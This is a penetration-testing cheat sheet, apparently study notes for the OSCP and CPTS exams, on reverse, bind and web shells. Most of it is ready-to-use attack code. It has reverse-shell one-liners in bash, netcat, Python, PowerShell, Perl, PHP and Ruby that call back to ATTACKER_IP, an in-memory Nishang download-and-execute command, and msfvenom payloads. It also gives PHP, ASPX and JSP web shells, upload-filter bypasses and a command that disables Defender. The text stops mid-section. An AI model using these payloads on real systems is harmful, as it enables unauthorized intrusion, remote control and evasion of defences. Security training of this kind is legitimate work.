# Shells — Reverse Shells, Bind Shells, Web Shells

Related: [[post_exploitation]] (stabilising in depth) · [[metasploit_msfvenom]] (generating payloads) · [[file_transfers]] · [[burpsuite]]

> **📚 Sources to keep open**
> 
> - InternalAllTheThings — [Reverse Shell Cheatsheet](https://swisskyrepo.github.io/InternalAllTheThings/cheatsheets/shell-reverse-cheatsheet/) — one-liners for nearly every language and tool (awk, Lua, Go, Java, Groovy, socat, OpenSSL…), plus TTY-spawn tricks. Use it when the target lacks bash, nc and Python.
> - [revshells.com](https://www.revshells.com/) — fills your IP/port into the same kind of one-liners, with encoding options.

## Contents

- [[#Before You Fire Anything|Before You Fire Anything]] — [[#2. Where does your payload run?|where it runs]] · [[#3. What's installed on the target?|what to choose]] · [[#4. Will the characters survive the trip?|encoding]] · [[#Blind? Prove execution before sending a shell|blind check]] · [[#Using revshells.com|revshells.com]]
- [[#Concepts|Concepts]] — [[#Reverse vs Bind|reverse vs bind]] · [[#Staged vs Stageless (msfvenom payloads)|staged vs stageless]] · [[#Cert scope — OSCP vs CPTS|cert scope]]
- [[#Listeners|Listeners]]
- [[#Reverse Shell One-Liners|Reverse Shell One-Liners]] — [[#Bash|bash]] · [[#Netcat|nc]] · [[#Python|python]] · [[#PowerShell (Windows)|powershell]] · [[#Nishang — Invoke-PowerShellTcp (reverse or bind)|nishang]] · [[#Perl / PHP / Ruby|perl/php/ruby]]
- [[#Bind Shells|Bind Shells]]
- [[#msfvenom — Quick Payloads|msfvenom — Quick Payloads]]
- [[#Writing a Payload File Cleanly (no quoting hell)|Writing a Payload File Cleanly]]
- [[#Web Shells|Web Shells]] — [[#Upload filter blocks your shell? Quick bypasses|upload bypass]] · [[#PHP|PHP]] · [[#ASPX (IIS / .NET)|ASPX]] · [[#JSP (Tomcat / Java)|JSP]] · [[#Upgrading a Web Shell to a Reverse Shell|upgrade to revshell]]
- [[#Upgrading a Shell — from "dumb" to a full TTY|Upgrading a Shell (PTY / TTY)]] — [[#Method 2 — Python PTY + stty (the classic, memorise this)|python + stty]] · [[#Method 3 — no Python: other ways to get a PTY|no python]] · [[#Method 4 — socat (the most stable shell)|socat]] · [[#Method 5 — rlwrap (arrow keys + history, any OS)|rlwrap]] · [[#Windows shells|Windows]] · [[#From Meterpreter — PTY shell|from Meterpreter]] · [[#Upgrade — at a glance|at a glance]]
- [[#Troubleshooting|Troubleshooting]]
- [[#Exam Tips (CPTS / OSCP)|Exam Tips]]

---

## Before You Fire Anything

Almost every "it won't connect / nothing lands" comes from one of four things: **wrong IP**, **no listener**, **wrong payload for where it runs**, or **characters mangled on the way**. Check them in this order.

### 1. Your IP and a listener

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
ip addr show tun0        # YOUR IP = the VPN tun0 address (10.10.x.x on HTB) — not eth0, not the target's subnet
nc -lvnp 4444            # LISTENER FIRST, every time — before you trigger anything
```

### 2. Where does your payload run?

This decides the **form** of the payload — the same reverse shell is written differently depending on what executes it.

|Your input ends up…|Example|Payload form|revshells.com → pick|
|---|---|---|---|
|In a **system shell** (command injection, `system()`, a cron line, an SSH command)|`; id` works in a ping form|A **shell one-liner** — wrap bash-only syntax in `bash -c '…'` because `sh` (dash) often runs it|**Reverse** tab → `Bash -i` / `nc mkfifo` / `Python3 #1`|
|In a **file you upload** that the web server executes|upload form, writable FTP/SMB webroot|**Code in the server's language, with its tags** (`<?php … ?>`, `<% … %>`)|`PHP PentestMonkey` / `PHP Ivan Sincek` (PHP) · **MSFVenom** tab → `aspx` / `war`|
|As **code** inside a language interpreter (`eval`, template injection, a script you can edit)|SSTI, Node `eval`, an editable `.py` run by cron|The **language's own** statements, not a shell command|`Python3 #2`, `node.js`, `PHP proc_open`… — or call `system("bash -c '…'")` from that language|
|On **Windows** (cmd or PowerShell)|IIS RCE, MSSQL `xp_cmdshell`, Windows service|PowerShell (often **Base64**), or upload `nc.exe` / an `.exe`|`PowerShell #3 (Base64)` · `nc.exe -e` · `Windows ConPty` · MSFVenom `exe`|
|You can only **upload a binary** / no interpreter|SUID path hijack, service binary, no bash/python|A compiled payload|**MSFVenom** tab → `elf` (Linux) / `exe` (Windows) — match **x64/x86**|

> **The tag rule, both ways:** in a **file** → `<?php … ?>`. On the **command line** → `php -r '…'` / `bash -c '…'`. Paste the CLI form into an uploaded file and the server just prints it as text; paste `<?php` into a shell and it's a syntax error.

### 3. What's installed on the target?

Pick a one-liner that uses something that **exists**.

```bash
# ── TARGET MACHINE (Linux) ────────────────────────────────────
which bash sh nc ncat busybox python3 python python2 perl php ruby socat curl wget 2>/dev/null
nc -h 2>&1 | head -2       # which netcat? ("-e" listed = traditional; OpenBSD has no -e)
```

```powershell
# ── TARGET MACHINE (Windows) ──────────────────────────────────
where powershell nc.exe certutil 2>nul
$PSVersionTable.PSVersion          # PowerShell version
[Environment]::Is64BitProcess      # 64-bit? → pick x64 payloads
```

**Choose by what you found** — names match the dropdown on [revshells.com](https://www.revshells.com/):

|Target has…|First choice|If that fails|Notes|
|---|---|---|---|
|**bash**|`Bash -i` wrapped: `bash -c 'bash -i >& /dev/tcp/IP/PORT 0>&1'`|`Bash 196`, `Bash read line`|`/dev/tcp` is bash-only — dies under `sh` without the wrapper|
|**python3 / python**|`Python3 #1`|`Python #1` (Python 2), `Python3 shortest`|Spawns a **PTY** → half-upgraded from the start|
|**nc without `-e`** (OpenBSD — most distros)|`nc mkfifo`|`BusyBox nc -e`|The usual one on modern Linux|
|**nc / ncat with `-e`**|`nc -e` / `ncat -e`|`ncat udp`|Rare today; check `nc -h`|
|**busybox only** (minimal images, routers, containers)|`BusyBox nc -e`|`busybox sh` + `nc mkfifo`|`busybox` often bundles its own `nc`|
|**socat**|`socat #2 (TTY)`|`socat #1`|Gives a **fully interactive** shell straight away|
|**perl**|`Perl`|`Perl no sh`|Common on old/minimal Unix|
|**php** (CLI)|`PHP proc_open` / `PHP exec`|`PHP shell_exec`, `PHP system`|The fd-3 `PHP exec` form is flaky — see [[#Perl / PHP / Ruby]]|
|**ruby / node / lua / awk / telnet…**|The matching entry (`Ruby`, `node.js`, `Lua #1`, `Awk`, `telnet`)|—|revshells has a one-liner for each|
|**Windows + PowerShell**|`PowerShell #3 (Base64)`|`PowerShell #2`, `#4 (TLS)`|Base64 avoids quoting problems; Defender/AMSI may block — then `nc.exe`|
|**Windows, PowerShell blocked**|Upload `nc.exe` → `nc.exe -e`|MSFVenom `exe`|Get files on → [[file_transfers]]|
|**Nothing usable**|MSFVenom `elf` / `exe` uploaded and run|—|Stageless (`shell_reverse_tcp`) → catch with `nc`|

### 4. Will the characters survive the trip?

Reverse shells are full of `&`, `>`, `|`, `'`, `"` and spaces — the exact characters URLs, JSON and shell quoting break. revshells.com's **Encoding** dropdown does the conversions below.

|Your payload travels…|Problem|Fix|
|---|---|---|
|In a **URL parameter** (`?cmd=`)|`&`, space, `>`, `+` mean other things in URLs|**URL encode** — revshells "URL Encode", or `curl -G … --data-urlencode "cmd=…"`|
|Through **two layers** (a URL that gets decoded twice, a proxy)|Single encoding gets undone too early|revshells "Double URL Encode"|
|Through a filter that **blocks characters** or breaks quotes|`'`, `"`, `&` rejected or mangled|**Base64** it: `echo <b64> \| base64 -d \| bash` (Linux)|
|Into **PowerShell**|Nested quotes|`PowerShell #3 (Base64)` — uses `powershell -e <base64>` (UTF-16LE)|
|Into a **JSON / XML** body|`"` and `<` break the document|Escape (`\"`) or use the Base64 form|

```bash
# ── ATTACKER MACHINE — build a Base64 payload by hand ─────────
echo -n "bash -i >& /dev/tcp/10.10.14.4/4444 0>&1" | base64 -w0
#   → YmFzaCAtaSA+JiAv...
# what you send (no quotes/& left to break):
echo YmFzaCAtaSA+JiAv... | base64 -d | bash
```

### Blind? Prove execution before sending a shell

No output from your command? Make the target **contact you** first — then you know it runs your commands, and that it can reach your IP.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo tcpdump -i tun0 icmp                 # then make the target run:  ping -c 2 <your tun0 IP>
python3 -m http.server 8000               # or:                          curl http://<your IP>:8000/proof
```

`ICMP echo request` lines / a `GET /proof` in the server log = **code execution confirmed**. Nothing arrives → your command isn't running (fix the injection), or outbound traffic is blocked (try port 80/443, or a bind shell).

### Using revshells.com

1. Enter **IP** (your tun0) and **Port** at the top.
2. Pick the tab: **Reverse** · **Bind** · **MSFVenom** (copy-ready `msfvenom` commands) · **HoaxShell** (HTTP-based Windows shells).
3. Filter by **OS** (Linux / Windows / Mac), then pick the payload from the table above.
4. Set **Shell** (`sh`, `bash`, `cmd`, `powershell`…) and **Encoding** (none / URL / Double URL / Base64).
5. Copy the matching **Listener** command too (nc, rlwrap, pwncat, socat…) — and start it **before** you fire.

> **Offline exam?** revshells.com needs internet on your machine (fine on OSCP/CPTS, where your machine is online). You can also run it locally: it's open source (`0dayCTF/reverse-shell-generator` on GitHub). The one-liners in this note cover the common cases either way.

---

## Concepts

### Reverse vs Bind

|Type|Who connects|When to use|
|---|---|---|
|**Reverse shell**|Target connects back to you|Default — works through NAT and most firewalls (outbound is rarely blocked)|
|**Bind shell**|You connect to the target|Target can't make outbound connections, but you can reach a port on it → [[#Bind Shells]]|
|**Web shell**|You send commands over HTTP|You can write a file the web server executes; good stepping stone to a reverse shell|

### Staged vs Stageless (msfvenom payloads)

|Type|How it works|Catch with|
|---|---|---|
|**Stageless** (`shell_reverse_tcp`)|Whole payload in one file|`nc -lvnp <port>` or `multi/handler`|
|**Staged** (`shell/reverse_tcp`)|Small stager fetches the rest from your listener|`multi/handler` only — netcat can't serve the stage|

> **Spot the difference by the slash:** `windows/x64/shell_reverse_tcp` (underscore) = stageless; `windows/x64/shell/reverse_tcp` (slash) = staged. Prefer **stageless + netcat** — it keeps you off Metasploit (⚠️ OSCP: one-use limit).

### Cert scope — OSCP vs CPTS

||OSCP|CPTS|
|---|---|---|
|**Metasploit / Meterpreter**|**One machine only** in the exam — spend it wisely; do everything else with manual shells (nc/socat/one-liners)|No such limit — use it freely, but know the manual route anyway|
|**msfvenom**|Allowed and unlimited (it's not "using Metasploit to exploit") — generate stageless payloads, catch with `nc`|Allowed|
|**Auto-exploit scanners**|No Nessus/OpenVAS/sqlmap `--os-shell` auto-chains|Fewer restrictions, but document every step|
|**Emphasis**|Manual, repeatable, screenshot each step for the report|Chaining, pivoting, AD — shells often ride through a SOCKS proxy (see [[pivoting]])|

> Through a **pivot / SOCKS proxy** (common on CPTS) a reverse shell back to your box may not route — the target can't reach your `tun0`. Either catch it on the pivot host, or use a **bind shell** and connect through the proxy with `proxychains`.

---

## Listeners

Always start the listener **before** triggering the payload.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
nc -lvnp 4444                 # stageless shells
rlwrap nc -lvnp 4444          # + arrow keys/history (great for Windows shells)
pwncat-cs -lp 4444            # Linux: auto-upgrades to a full TTY

# Metasploit multi/handler — staged payloads / Meterpreter
msfconsole -q -x "use exploit/multi/handler; set PAYLOAD <exact payload>; set LHOST tun0; set LPORT 4444; run -j"
```

> Ports below 1024 need `sudo`. If 4444 never connects, try **80 / 443 / 8080** — egress filtering usually allows web ports.

---

## Reverse Shell One-Liners

Replace `ATTACKER_IP` (your **tun0** IP) and `4444`. If one fails, try the next — what's installed varies. Quick check: `which bash nc ncat python3 python perl php ruby socat`.

### Bash

```bash
bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1

# Wrapped — use this whenever the command is run by `sh`, cron, a web app, or anything not bash:
bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'
```

> `/dev/tcp` is a **bash** feature. On Debian/Ubuntu `/bin/sh` is **dash**, which doesn't have it — so the bare version fails whenever something else runs your command through `sh` (PHP `system()`, cron, most web apps). The `bash -c '…'` wrapper fixes that. **When in doubt, always wrap.**

### Netcat

```bash
# With -e (ncat / traditional netcat)
nc -e /bin/bash ATTACKER_IP 4444

# Without -e (OpenBSD netcat — most modern distros) — a named pipe stands in for -e
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc ATTACKER_IP 4444 > /tmp/f

# Bind shell version (target listens, you connect) → see Bind Shells below
```

> **How the mkfifo shell works:** `/tmp/f` is a pipe. Whatever arrives from your nc is written into it, `cat` feeds it to `/bin/sh`, and the shell's output goes back out through nc — a loop that recreates `-e`. **`nc -e` is stripped from most modern netcat**, so this is usually the one you need; `nc -h` tells you which variant you have.

### Python

```bash
python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("ATTACKER_IP",4444));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/bash")'
# Python 2: same with `python`
```

> Prefer this when Python's present — it spawns a **PTY**, so the shell is half-stabilised from the start.

### PowerShell (Windows)

```powershell
# ── TARGET MACHINE — from cmd.exe / command injection / Run dialog → wrapper + double quotes ──
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKER_IP',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

> **Already at a `PS>` prompt?** Paste only what's **inside** the double quotes (starting `$client = New-Object …` and ending `$client.Close()`), without `powershell -nop -c "` and the closing `"`.

**What the one-liner does** (so you can fix or adapt it):

|Part|Does|
|---|---|
|`powershell -nop -c "…"`|Start PowerShell from cmd, skip the user profile (`-nop`), run the code in quotes (`-c`)|
|`New-Object System.Net.Sockets.TCPClient('IP',PORT)`|Connect to your listener. **The only part you change**|
|`$stream.Read(…)` loop|Read each command you type|
|`iex $data 2>&1 \| Out-String`|**Run** it (`iex` = Invoke-Expression) and capture output + errors as text|
|`'PS ' + (pwd).Path + '> '`|Build the `PS C:\…>` prompt you see|
|`$stream.Write(…)`|Send the result back to you|

> **Defender/AMSI often blocks this exact string**, because it's public and well known. Alternatives: upload `nc.exe` and run `nc.exe ATTACKER_IP 4444 -e cmd`, or use an msfvenom `shell_reverse_tcp` `.exe`. For passing it through a web shell, base64-encode it for `-EncodedCommand` (UTF-16LE): `echo -n '<ps one-liner>' | iconv -t UTF-16LE | base64 -w0` → `powershell -enc <b64>`.

**Blocked with `This script contains malicious content and has been blocked by your antivirus software`?** That's Defender. Options:

```powershell
# ── TARGET MACHINE (PowerShell) ───────────────────────────────
Get-MpComputerStatus | select RealTimeProtectionEnabled, AntivirusEnabled   # is Defender on?
Get-MpPreference | select -Expand ExclusionPath                           # folders Defender ignores → put your tools there

# Only if you're ALREADY local admin (elevated PowerShell): switch real-time protection off
Set-MpPreference -DisableRealtimeMonitoring $true
```

> Turning Defender off needs **admin** rights, so it's not a way to get your **first** shell, only a way to run more tools once you're admin. It's loud: note it in the report and switch it back on at the end (`$false`). Not admin yet → use `nc.exe`, an msfvenom `.exe` or another method instead.

### Nishang — Invoke-PowerShellTcp (reverse or bind)

The same shell as the one-liner, as a ready-made script from the **Nishang** collection (on Kali: `/usr/share/nishang/`). Cleaner output than the one-liner and it also does **bind** shells.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
cp /usr/share/nishang/Shells/Invoke-PowerShellTcp.ps1 ./shell.ps1
echo 'Invoke-PowerShellTcp -Reverse -IPAddress ATTACKER_IP -Port 4444' >> shell.ps1   # call it at the end → runs on load
python3 -m http.server 8000
nc -lvnp 4444
```

```powershell
# ── TARGET MACHINE — download and run in memory ───────────────
powershell -nop -c "IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER_IP:8000/shell.ps1')"
```

> **Bind version:** append `Invoke-PowerShellTcp -Bind -Port 7777` instead, then `nc -nv <target_IP> 7777`. Defender knows Nishang too, so expect the same AMSI blocks.

### Windows — nc.exe

```powershell
C:\Windows\Temp\nc.exe ATTACKER_IP 4444 -e cmd.exe
```

### Perl / PHP / Ruby

```bash
perl -e 'use Socket;$i="ATTACKER_IP";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'
php -r '$sock=fsockopen("ATTACKER_IP",4444);exec("/bin/sh -i <&3 >&3 2>&3");'
ruby -rsocket -e 'exit if fork;c=TCPSocket.new("ATTACKER_IP","4444");while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'
```

> **The PHP `<&3 >&3 2>&3` one-liner is the flaky one** — it assumes the socket is file descriptor 3. If it connects then dies instantly (looks like "returns 0"), the fd isn't 3. Fixes, in order: (1) you already have a webshell → **don't use this at all**, fire the bash payload through `?cmd=` instead (see [[#Upgrading a Web Shell to a Reverse Shell]]); (2) use the proc_open form: `php -r '$s=fsockopen("ATTACKER_IP",4444);$p=proc_open("/bin/sh -i",array(0=>$s,1=>$s,2=>$s),$pipes);'`; (3) try fd 4 or 5. Remember: this is the **CLI** form — in an uploaded file it must be `<?php … ?>`.

### Choosing the Right One

|Situation|Use|
|---|---|
|Linux, bash present|`bash -c 'bash -i >& /dev/tcp/…'`|
|Linux, nc without `-e`|mkfifo + nc|
|Python on target|Python one-liner (spawns a PTY — more stable)|
|Already have a webshell / RCE|bash payload through `?cmd=` with `--data-urlencode` (not a PHP revshell file)|
|Windows|`nc.exe -e cmd` → PowerShell one-liner → msfvenom exe|
|Lots of options|[revshells.com](https://www.revshells.com/) generates all of these for your IP/port|

---

## Bind Shells

The **target listens** on a port and **you connect** to it. The reverse of a reverse shell.

**Use it when** the target **can't connect out** to you (egress blocked, or no route back through a pivot / SOCKS proxy on CPTS), but **you can reach a port on it**.

**Why it's the second choice:** the connection comes **in** to the target, so host firewalls (ufw, iptables, Windows Firewall) and network firewalls/NAT often block it. A reverse shell goes **out**, which is usually allowed.

> **A listener alone is not a shell.** `nc -lvnp 7777` on the target plus `nc -nv <target> 7777` from you only passes **text** between two terminals (HTB's "Hello Academy" demo). It becomes a shell when the listener **runs a shell** and connects it to the socket, as in the payloads below.

### Step 1 — Start the bind payload on the target

Pick one that uses something installed on the target (`which nc ncat python3 socat`). Use a **high port** (> 1024: no root needed).

```bash
# ── TARGET MACHINE (Linux) ────────────────────────────────────
# nc WITHOUT -e (OpenBSD — most distros): named pipe, same trick as the reverse version
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc -l <MACHINE_IP> 7777 > /tmp/f
#   OpenBSD nc: nc -l <ip> <port> (HTB's form) · traditional nc: nc -lvnp 7777 instead

# nc / ncat WITH -e
nc -lvnp 7777 -e /bin/bash
ncat -lvnp 7777 -e /bin/bash

# Python — also gives a PTY (half-upgraded from the start)
python3 -c 'import socket,os,pty;s=socket.socket();s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1);s.bind(("0.0.0.0",7777));s.listen(1);c,a=s.accept();[os.dup2(c.fileno(),f) for f in (0,1,2)];pty.spawn("/bin/bash")'

# socat — full TTY (connect with the socat command in Step 2)
socat TCP-LISTEN:7777,reuseaddr EXEC:'bash -li',pty,stderr,setsid,sigint,sane
```

```powershell
# ── TARGET MACHINE (Windows) ──────────────────────────────────
C:\Windows\Temp\nc.exe -lvnp 7777 -e cmd.exe       # upload nc.exe first → [[file_transfers]]
#   PowerShell bind: Nishang Invoke-PowerShellTcp -Bind -Port 7777 (see Nishang above) · revshells.com → Bind tab
```

> `0.0.0.0` = listen on **every** interface. HTB's example binds to the target's own IP (`nc -l 10.129.41.200 7777`), which also works, but only on that one interface.

### Step 2 — Connect from your machine

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
nc -nv <target_IP> 7777                          # nc / ncat / python / Windows binds
#   Connection to 10.129.41.200 7777 port [tcp/*] succeeded!   then the target's prompt
socat FILE:`tty`,raw,echo=0 TCP:<target_IP>:7777  # socat bind → full TTY straight away
proxychains nc -nv <internal_IP> 7777            # through a SOCKS pivot (CPTS) → [[pivoting]]
```

Then upgrade it like any other shell → [[#Upgrading a Shell — from "dumb" to a full TTY|Upgrading a Shell]].

### Troubleshooting

|Symptom|Cause|Fix|
|---|---|---|
|`Connection refused`|Nothing listening: payload didn't start, wrong port, or it exited|Check on the target: `ss -tlnp \| grep 7777`|
|Hangs, then times out|A **firewall** drops the incoming connection|`nmap -p 7777 <target>` → `filtered` = blocked. Try another port (80/443/8080 if free), or use a reverse shell|
|Connects, no prompt|Shell is there, just not echoing a prompt|Type `id` + Enter|
|Works once, then gone|Most binds accept **one** connection and exit|Restart the payload. socat: add `,fork` to `TCP-LISTEN` for repeat connections|
|`nc: invalid option -- 'e'`|OpenBSD netcat|The mkfifo version|

> **A bind shell is open to anyone who can reach that port**, not just you. Kill it as soon as you have a better shell, and list it in the report's cleanup section → [[reporting]].

---

## msfvenom — Quick Payloads

When a one-liner won't fit (no interpreter, you need a binary/ASPX/WAR, or an upload wants a real file). All **stageless** so plain `nc -lvnp 4444` catches them — this is msfvenom, **not** "using Metasploit to exploit", so it's fine for OSCP. `LHOST` accepts the literal interface name `tun0`.

```bash
# ── ATTACKER MACHINE ── (LHOST = your tun0 IP, or literally tun0)
# Linux ELF
msfvenom -p linux/x64/shell_reverse_tcp LHOST=tun0 LPORT=4444 -f elf -o shell.elf
# Windows EXE
msfvenom -p windows/x64/shell_reverse_tcp LHOST=tun0 LPORT=4444 -f exe -o shell.exe
# ASPX (IIS)
msfvenom -p windows/x64/shell_reverse_tcp LHOST=tun0 LPORT=4444 -f aspx -o shell.aspx
# WAR (Tomcat manager upload)
msfvenom -p java/jsp_shell_reverse_tcp LHOST=tun0 LPORT=4444 -f war -o shell.war
# PHP (raw; prepend "<?php " if the file isn't already wrapped)
msfvenom -p php/reverse_php LHOST=tun0 LPORT=4444 -f raw -o shell.php
```

```bash
# ── Catch it ──
nc -lvnp 4444                 # stageless (the payloads above)
# staged payload instead (shell/reverse_tcp)? → multi/handler only
```

> **32-bit target?** Swap `x64` → `x86` (or drop the arch). A 64-bit payload won't run on a 32-bit host.

---

## Writing a Payload File Cleanly (no quoting hell)

Reverse-shell files are full of `"`, `'` and `>&`, which wreck `echo`. Don't fight it:

```bash
# ── best: heredoc with a QUOTED terminator (everything literal, no expansion) ──
cat > shell.phtml <<'EOF'
<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'"); ?>
EOF

# ── or skip quoting entirely ──
nano shell.phtml        # paste, Ctrl+O, Enter, Ctrl+X

# ── verify before uploading ──
cat shell.phtml         # must start <?php and end ?>, quotes intact
```

> `<<'EOF'` (quoted) = literal; `<<EOF` (unquoted) would try to expand `$` and backticks and mangle the payload. The interactive heredoc shows a `>` continuation prompt per line — that's bash waiting, not something you type.

---

## Web Shells

A web shell is a server-side script that runs commands sent over HTTP. Use it when you can **write a file the web server will execute** — through a file upload, or because you already have command execution and want something persistent.

**Workflow:** get a script into the webroot → request it with a command → upgrade to a reverse shell.

### Writing a Shell to the Webroot (from blind RCE)

If an exploit gives you **command execution without output** (or a clunky one-shot), write a web shell into the webroot so you can run commands — and see their output — through the browser.

**Step 1 — find the webroot.** Defaults:

|Web server|Default webroot|
|---|---|
|Apache (Debian/Ubuntu)|`/var/www/html/`|
|Nginx (Debian/Ubuntu package)|`/var/www/html/`|
|Nginx (RHEL/CentOS package)|`/usr/share/nginx/html/`|
|Nginx (compiled from source)|`/usr/local/nginx/html/`|
|IIS|`C:\inetpub\wwwroot\`|
|XAMPP|`C:\xampp\htdocs\` (Linux: `/opt/lampp/htdocs/`)|

Defaults are only a starting guess — the real one is in the server config:

```bash
# ── TARGET MACHINE (via your RCE) ─────────────────────────────
grep -ri "DocumentRoot" /etc/apache2/ /etc/httpd/ 2>/dev/null
grep -ri "root " /etc/nginx/sites-enabled/ /etc/nginx/nginx.conf 2>/dev/null
```

**Step 2 — write the shell.** Match the language the server runs (PHP on Apache/Nginx, ASPX on IIS).

```bash
# ── TARGET MACHINE (Linux, via your RCE) ──────────────────────
echo '<?php system($_REQUEST["cmd"]); ?>' > /var/www/html/shell.php
```

```powershell
# ── TARGET MACHINE (Windows/IIS, via your RCE) — download an ASPX shell into the webroot
certutil -urlcache -split -f http://ATTACKER_IP:8000/shell.aspx C:\inetpub\wwwroot\shell.aspx
```

**Step 3 — use it.**

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
curl "http://TARGET_IP/shell.php?cmd=id"
```

> **Can't write there?** The web server user (`www-data`, `apache`, `IIS APPPOOL\…`) may not own the webroot. Try a writable subfolder (`uploads/`, `images/`, `cache/`) — find one with `find /var/www -writable -type d 2>/dev/null`.

### Pre-built Web Shells on Kali

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
ls /usr/share/webshells/            # php, asp, aspx, jsp, perl…
cp /usr/share/webshells/php/php-reverse-shell.php .     # PentestMonkey — edit $ip and $port
```

**Laudanum** (`/usr/share/laudanum/`: asp, aspx, jsp, php…, also on Pwnbox): ready-made shells in many languages, e.g. `cp /usr/share/laudanum/aspx/shell.aspx .` for IIS.

> ⚠️ **Edit the allowed-IP list first.** Laudanum shells only answer requests from IPs listed in the file (`allowedIps` / `$allowedIPs`, default `127.0.0.1` / `::1`). Add **your tun0 IP**, or the uploaded shell just shows a blank or error page. Read the comments at the top of each file before using it.

**Antak** (`/usr/share/nishang/Antak-WebShell/antak.aspx`): an ASPX shell for **IIS** that runs **PowerShell**, with buttons for upload/download and running scripts. It shows a **login page**: set your own user/password around line 14 of the file before uploading (defaults: `Disclaimer` / `ForLegitUseOnly`).

> PentestMonkey's `php-reverse-shell.php` uses `proc_open` with proper stream handling — far more reliable than the fd-3 `exec("/bin/sh -i <&3…")` one-liner. Rename to a bypass extension (`.phtml`/`.php5`) if the upload filter blocks `.php`.

### Upload filter blocks your shell? Quick bypasses

Many upload forms only check **what the browser claims** the file is. Intercept the upload in **Burp** (Proxy → Intercept on, browser proxy `127.0.0.1:8080`), change the request, then Forward:

|Filter checks…|Bypass|
|---|---|
|**Content-Type** header (`application/x-php` rejected)|Change it to `Content-Type: image/gif` (or `image/png`, `image/jpeg`). Keep the `.php` name and content|
|**Extension** blacklist (`.php` blocked)|`.phtml`, `.php5`, `.php7`, `.phar` (PHP) · `.aspx` → `.asp`, `.asa`, `.cer` (IIS)|
|**File content** ("is it really an image?")|Start the file with the GIF magic bytes: `GIF89a;` on the first line, then `<?php … ?>`|

Same without Burp: curl lets you set the type yourself:

```bash
curl -F "<field>=@shell.php;type=image/gif" http://<target>/upload.php    # <field> = the form's file input name (see page source / Burp)
```

> **Then find where it landed** (e.g. HTB's rConfig: `/images/vendor/<name>.php`): check the page source of where the image is shown, or `gobuster` the upload folder. Upload filters in depth come in HTB's _File Upload Attacks_ module.

> **Web shells get deleted** (cleanup jobs, other users), and they're clumsy (one command per request, `&&` may not work). Use one to launch a **reverse shell** straight away (below), then delete the uploaded file, and note its name, path and MD5 for the report → [[reporting]].

### PHP

```php
<?php system($_REQUEST["cmd"]); ?>
```

`$_REQUEST` accepts the parameter from GET **or** POST. Wrap the output in `<pre>` for readable formatting in a browser:

```php
<?php echo "<pre>" . shell_exec($_REQUEST["cmd"]) . "</pre>"; ?>
```

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
curl "http://TARGET_IP/uploads/shell.php?cmd=id"
curl -X POST -d "cmd=id" http://TARGET_IP/uploads/shell.php    # POST keeps the command out of access logs
```

> **On a real engagement**, add a check so only you can use it (e.g. require a secret parameter), and delete it afterwards — an open web shell left behind is a vulnerability you created. Note it in your report.

### ASPX (IIS / .NET)

```aspx
<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<%
if (Request["cmd"] != null) {
    Process p = new Process();
    p.StartInfo.FileName = "cmd.exe";
    p.StartInfo.Arguments = "/c " + Request["cmd"];
    p.StartInfo.UseShellExecute = false;
    p.StartInfo.RedirectStandardOutput = true;
    p.Start();
    Response.Write("<pre>" + p.StandardOutput.ReadToEnd() + "</pre>");
}
%>
```

### JSP (Tomcat / Java)

```jsp
<%@ page import="java.io.*" %>
<%
String cmd = request.getParameter("cmd");
if (cmd != null) {
    Process p = Runtime.getRuntime().exec(new String[]{"/bin/sh", "-c", cmd});
    BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()));
    String line; out.println("<pre>");
    while ((line = r.readLine()) != null) { out.println(line); }
    out.println("</pre>");
}
%>
```

> On Tomcat, JSP shells are usually deployed as a `.war` through the manager app (`msfvenom -f war`, or zip the JSP into a war).

### Upgrading a Web Shell to a Reverse Shell

Web shells are one-command-at-a-time and leave obvious log entries. Use them to launch a real shell, then work there. **This is the move once `?cmd=id` works — don't bother uploading a PHP reverse-shell file.**

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
nc -lvnp 4444

# Let curl URL-encode the payload for you (-G puts --data-urlencode into the query string)
curl -G "http://TARGET_IP/shell.php" --data-urlencode "cmd=bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'"
```

> **Why encoding matters:** spaces, `&`, `>` and `|` all have meaning in a URL. Pasting the raw payload into a browser or a plain `curl "…?cmd=…"` breaks it. `--data-urlencode` (or Burp's encoder) handles it for you. No leading `;` is needed here — a webshell runs your string directly, with no prior command to break out of.

---

## Upgrading a Shell — from "dumb" to a full TTY

A **TTY** (or **PTY**, pseudo-terminal) is what makes a terminal behave like a terminal. "Upgrading" means getting one on the target, then making **your** terminal pass keystrokes straight through to it.

**Are you in a real terminal yet?**

```bash
# ── TARGET MACHINE ────────────────────────────────────────────
